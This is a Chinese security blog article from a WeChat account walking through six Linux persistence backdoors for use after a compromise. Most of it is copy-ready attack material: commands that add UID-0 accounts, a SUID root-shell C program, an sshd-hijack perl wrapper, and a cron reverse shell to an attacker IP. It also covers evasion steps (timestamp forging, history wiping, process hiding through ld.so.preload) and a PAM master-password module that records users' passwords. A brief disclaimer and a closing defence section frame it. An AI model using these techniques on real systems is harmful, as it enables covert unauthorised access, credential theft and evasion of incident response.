原文地址：http://mp.weixin.qq.com/s?__biz=Mzg5NDgzNjU4Mw==&mid=2247491221&idx=1&sn=a021f93a98c5dbe165cb935b8d0bab82&chksm=c018d49df76f5d8b579d27f4a0099039593391811ea92455eb8d702487fb1b5061a213a08eb2

# 19 Linux 权限维持：从加账号到 Rootkit 的六种后门

公众号：菜鸟学安全 | 作者：炫彩之星 | 发布时间：2026-12-07 00:00

![封面图](19_Linux_权限维持：从加账号到_Rootkit_的六种后门_img_01.jpg)


Linux 的权限维持比 Windows 简单，因为没有域、没有组策略、也没有注册表那套自启动机制。手法少，但该有的都有：加账号、留 SUID 程序、开 SSH 入口、写计划任务、藏痕迹，最后还有 Rootkit 这种系统级的手段。

这篇把两篇笔记合并成一条线，按「上手难度 + 隐蔽程度」从低到高排：先讲最省事的加账号，再是 SUID 与 SSH，然后是计划任务定时回连，最后是隐藏技巧和 Rootkit。这样的顺序读下来，能看清一件事——Linux 上的权限维持，本质都是在改文件。

前提说明：加账号、改 `/etc/passwd`、动 PAM 这些操作风险不低，做之前先确认环境，别在客户生产机上试。文中技术只限技术交流。

## 一、加账号：最快的一条后门

最直接的办法就是留一个自己的账号。先搞清楚 UID 的概念：UID=0 是最高权限用户（root），但有些环境不允许 UID=0 的账号远程登录，所以要根据目标情况选择加什么号。

```
id            # 查看当前用户的 UID
id <用户名>    # 查看指定用户
groups <用户名>
```

![id 查看 UID 与所属组](19_Linux_权限维持：从加账号到_Rootkit_的六种后门_img_02.png)

**1. 有交互 shell，且允许 UID=0 远程登录。** 直接往 `/etc/passwd` 里追加一个 UID=0 的账号，再设置密码：

```
echo "test:x:0:0:root:/root:/bin/bash" >> /etc/passwd
passwd test
```

`/etc/passwd` 的格式是 `用户名:密码占位:UID:GID:描述:家目录:登录shell`，把 UID 和 GID 都写成 0，这个账号就是超级用户。

![追加 UID=0 账号并设置密码](19_Linux_权限维持：从加账号到_Rootkit_的六种后门_img_03.png)

这里要注意一点：登录时你的来源 IP 和机主原来的 IP 不一致，容易触发异地主登录告警，先判断目标是什么服务器再动手。

**2. 有交互 shell，但高版本不允许 UID=0 远程登录。** 退一步，加一个普通账号：

```
echo "xbb:x:1000:1000::/home/xbb:/bin/bash" >> /etc/passwd
passwd xbb
```

先能登进来，再用其他手段提权——权限维持的第一步常常只是"留个门"。

**3. 没有交互 shell、也没有回显。** 这种情况用一条命令把建号和改密一起做完：

```
useradd wxg -u 0 -o -g root -G root || echo "123456" | passwd --stdin wxg
```

`-u 0 -o` 是允许 UID 与已存在的 root 重复（`-o` 就是 allow duplicate UID），这样建出来的账号直接是 root 权限。

两个坑：

• 这条命令要**执行两次**才能生效

• Ubuntu 部分版本的 `passwd` 没有 `--stdin`，会报错，改用：

```
useradd wxg -u 0 -o -g root -G root || echo wxg:123456 | chpasswd
```

同样要执行两次，而且必须 root 用户执行——用 `sudo` 也会失败。

建低权限账号更简单：

```
useradd test
echo "123456" | passwd --stdin test
# Ubuntu 没有 --stdin 时：
echo test:123456 | chpasswd
```

想要复杂密码的高权限用户：

```
useradd -u 0 -o -g root -G root user | echo -e "1qazwsx2wsx\n1qazwsx2wsx" | passwd user
```

这条同样得执行两次、必须 root 执行，建出来的账号名是 `user`，密码 `1qazwsx2wsx`。

**4. 用 perl 直接写 /etc/passwd。** Linux 自带 perl，可以直接生成带盐值的密码，不需要 `passwd` 交互。先生成加密串：

```
perl -le 'print crypt("123456","addedsalt")'
```

把返回的密文直接拼进 `/etc/passwd`：

```
echo "test:adrla7IBSfTZQ:0:0:root:/root:/bin/bash" >> /etc/passwd
```

这样不用走 `passwd` 流程，也没有改密日志，适合没有交互的场景。

## 二、SUID 后门：留一个 setuid 程序

比加账号更隐蔽一点的做法：自己编一个程序，给它 SUID 位。之后任何用户执行它，都是以**文件所有者**（root）的权限运行。

先写一个 C 程序，作用是直接用 root 身份起一个 shell：

```
#include <unistd.h>

void main(int argc, char *argv[])
{
    setuid(0);
    setgid(0);
    if (argc > 1)
        execl("/bin/sh", "sh", "-c", argv[1], NULL);
    else
        execl("/bin/sh", "sh", NULL);
}
```

核心就是 `setuid(0)` 和 `setgid(0)`——把进程的有效 UID/GID 都切成 root，再 `execl` 一个 shell，于是拿到的是 root shell。

在 kali 上编译：

![编译 C 程序](19_Linux_权限维持：从加账号到_Rootkit_的六种后门_img_04.png)

```
gcc back.c -o back
```

![编译成功生成 back](19_Linux_权限维持：从加账号到_Rootkit_的六种后门_img_05.png)

把程序放进系统目录，并加上 SUID 位：

```
cp back /bin/
chmod u+s /bin/back
ll /bin/back
```

![复制到 /bin 并设置 SUID](19_Linux_权限维持：从加账号到_Rootkit_的六种后门_img_06.png)

![查看权限，s 位已生效](19_Linux_权限维持：从加账号到_Rootkit_的六种后门_img_07.png)

验证：普通用户执行它，拿到的就是 root：

```
back whoami
back
whoami
```

![普通用户执行 back 得到 root](19_Linux_权限维持：从加账号到_Rootkit_的六种后门_img_08.png)

这套手法的优点是稳定：只要文件在、SUID 位没被清，随时能提权。缺点是显眼——`find / -perm -u=s` 一跑就露，所以文件名要伪装得像系统程序。

## 三、SSH 后门：给自己留一个远程入口

**1. 公私钥免密登录。** 最常规也最稳的一条路。先在本机生成密钥对：

```
ssh-keygen -t rsa
```

保存路径填 `./id_rsa`，存到当前目录，然后连按两次回车。把公钥传到目标服务器，写进 `authorized_keys`：

```
mkdir /root/.ssh && touch /root/.ssh/authorized_keys
cat id_rsa.pub >> /root/.ssh/authorized_keys
chmod 600 /root/.ssh/authorized_keys
chmod 700 /root/.ssh
```

再确认 sshd 允许密钥登录：

```
vim /etc/ssh/sshd_config
```

```
RSAAuthentication yes
PubkeyAuthentication yes
```

之后就能直接带私钥登录，不用密码：

```
ssh -i id_rsa root@<目标IP>
```

这条路的关键是权限位：`.ssh` 必须是 700、`authorized_keys` 必须是 600，否则 sshd 会直接拒绝使用密钥。

**2. sshd 劫持：用 perl 脚本骗过认证。** 思路是把真的 `sshd` 换成一个 perl 包装脚本：正常连接照常转给真 sshd，但来自特定来源（脚本里按 `getpeername` 判断）的连接直接给一个 shell，不用密码。

脚本内容：

```
#!/usr/bin/perl
exec "/bin/sh" if (getpeername(STDIN) =~ /^..4A/);
exec {"/usr/bin/sshd"} "/usr/sbin/sshd", @ARGV;
```

原理是 `STDIN` 的 peer 信息里带着来源端口，匹配到特定特征（`..4A`）就直接 `exec /bin/sh`，其余情况原样转交给 `/usr/sbin/sshd`，所以正常用户完全无感。

开启 ssh 服务后连接：

```
ssh root@192.168.231.134 -p 12345
```

设计上无需密码就能登进去。但我这次**实验失败了**，脚本没能正常触发，所以这里没有成功的截图——手法本身是通的，卡在环境细节上。

登录后顺手把 shell 升级成完整终端，方便操作：

```
python -c 'import pty;pty.spawn("/bin/bash")'
```

再确认一下自己的登录痕迹长什么样：

```
w; who; last
ip addr
```

## 四、计划任务：定时回连

要的是「不用管它，它自己回来」，那就交给 crontab。先写一个反弹脚本，藏在 `/etc` 下：

```
vim /etc/.evil.sh
```

```
#!/bin/bash
bash -i >& /dev/tcp/<攻击机IP>/80 0>&1
```

加上执行权限：

```
chmod +x /etc/.evil.sh
```

然后用 `crontab -e` 或直接改 `/etc/crontab` 挂上去：

```
vim /etc/crontab
cat /etc/crontab      # 确认写入结果
```

设置成每分钟跑一次：

```
*/1 * * * * root /etc/.evil.sh
```

最后在攻击机上用 nc 监听对应端口，等它自己连回来。

文件名前面加点（`.evil.sh`）、放在 `/etc` 里，是为了混在系统文件堆里不容易被一眼看到——这也是下一节要讲的核心思路。

## 五、隐藏：让后门不被发现

留了后门还要藏得住。日常排查里，蓝队最常用的切入点就是**文件修改时间**和**可疑文件列表**，所以隐藏也从这两处下手。

**1. 隐藏文件。** Linux 下文件名以点开头就是隐藏文件，`ls` 看不到：

```
touch .test.txt
ls -l
ls -al
```

![点开头的文件在 ls 下不可见，ls -al 才显示](19_Linux_权限维持：从加账号到_Rootkit_的六种后门_img_09.png)

**2. 伪造时间戳。** 假设原站文件都是 2020 年的，你传上去的木马是今天的，一眼就被挑出来。解决办法是复制已有文件的时间属性：

```
touch -r index.php shell.php
```

实测：先建一个 2.php（今天的），再把 shell.php 的时间属性"复制"给 3.php——3.php 的修改时间就变成了 2020 年，跟老文件混在一起：

![touch -r 复制时间属性](19_Linux_权限维持：从加账号到_Rootkit_的六种后门_img_10.png)

![2.php 是今天，3.php 显示 2020 年](19_Linux_权限维持：从加账号到_Rootkit_的六种后门_img_11.png)

**3. chattr 文件锁定。** 用 `chattr` 给文件加不可变属性，连 root 都删不掉、改不了：

```
chattr +i evil.php     # 锁定
rm -rf evil.php        # 提示 Operation not permitted
lsattr evil.php        # 查看属性
chattr -i evil.php     # 解除锁定
rm -rf evil.php        # 才能真正删除
```

![chattr +i 后连 root 也删不掉](19_Linux_权限维持：从加账号到_Rootkit_的六种后门_img_12.png)

这个属性用 `ls -l` 是看不出来的，只有 `lsattr` 能看到——等于给自己上了把别人打不开的锁。

**4. 清理命令历史。** shell 里执行的命令会记录到 `~/.bash_history`。先开无痕模式，后面的操作就不记录了：

```
set +o history      # 关闭记录
set -o history      # 恢复记录
```

小技巧：命令前面加一个空格，这条命令本身也不会进历史。

已经记录了怎么办？按行号删同一条：

```
history | grep "keyword"     # 找出目标命令的行号
history -d <行号>            # 删除这一条
```

批量清理只保留前 100 条：

```
sed -i '100,$d' .bash_history
```

`history -c` 是最粗暴的，直接清空当前会话历史：

![history -c 清空历史](19_Linux_权限维持：从加账号到_Rootkit_的六种后门_img_13.png)

**5. 进程隐藏：LD_PRELOAD 劫持。** 前面都是藏文件，这个藏的是进程——管理员 `ps` 也看不到。工具是 libprocesshider，原理是预加载一个动态库，劫持读取 `/proc` 的函数，把指定名字的进程过滤掉。

```
make
gcc -Wall -fPIC -shared -o libprocesshider.so processhider.c -ldl
sudo mv libprocesshider.so /usr/local/lib/
```

然后让动态链接器全局加载它：

```
echo /usr/local/lib/libprocesshider.so >> /etc/ld.so.preload
```

之后 `ps aux`、`lsof -ni` 都查不到那个进程了。

**6.****`\r`****后门：藏在文件里。** 这个技巧和前面的思路都不一样——在文件开头插入回车符，`cat` 输出时前面的内容会被覆盖掉，看起来像空的：

```
# 文件内容原本是 123\r456
cat 1.txt
# 实际输出：456
```

用 `vim` 打开才看得到完整内容（`123456`，中间夹着回车）。适合藏配置片段、账号密码之类的东西——别人 `cat` 一眼扫过去，看到的是后面的内容。

## 六、Rootkit：系统级隐藏

前面所有手法都还在「文件层面」，Rootkit 是另一个层级：替换系统文件甚至改内核，让后门在系统层面隐形。

Rootkit 一般和木马、后门结合使用，主要分两类：

• **文件级别**：通过漏洞进入后修改系统重要文件，合法文件被木马替代，外壳看起来正常，里面是后门

• **内核级别**：比文件级更高级，攻击者拿到系统底层控制权后修改内核，截获程序提交给内核的命令，重定向到自己选的程序上运行

常用工具有 Reptile——一款 rootkit 后门，项目地址 `github.com/f0rb1dd3n/Reptile`。

**PAM 后门。** PAM 是 Linux 的认证模块，登录验证和各类基础服务都靠它。认证流程是：先确定服务类型，加载 `/etc/pam.d` 下对应的配置文件，最后调用 `/lib/security` 下的认证模块。

所以改 PAM 的认证逻辑，就能做出一个万能密码：

```
1、获取目标系统使用的 PAM 版本，下载对应版本的 PAM 源码
2、解压，修改 pam_unix_auth.c，加入万能密码逻辑
3、编译安装 PAM
4、编译产物在 modules/pam_unix/.libs/pam_unix.so，复制到 /lib64/security 覆盖原文件
5、之后即可用万能密码登录，同时用户名密码会被记录到你指定的文件里
```

这条路的价值在于：不新增账号、不改 `/etc/passwd`，用任意用户名配万能密码就能登，且顺带记录别人的密码。

## 写在最后

六种手法按隐蔽程度排下来，其实能看出一个共同点：**Linux 的权限维持几乎全是"改文件"**——改 `/etc/passwd` 加号、改 `/bin` 下的程序加 SUID 位、改 `authorized_keys` 或 `sshd`、改 `/etc/crontab`、改文件时间戳和属性、改 `ld.so.preload`、改 `pam_unix.so`。

所以防守方最有效的思路也是文件：对这几个位置做完整性校验（AIDE、rkhunter、chkrootkit），SUID 文件建基线、新增即告警，`/etc/passwd`、`authorized_keys`、`crontab`、`ld.so.preload` 全部纳入监控，PAM 模块定期比对哈希。文件一动，就露馅。

反过来也说明一件事：Linux 没有 Windows 那样丰富的自启动机制，手法少、套路固定，排查面其实比 Windows 小得多。内容不多，建议一条条在虚拟机里过一遍，动手比看快。
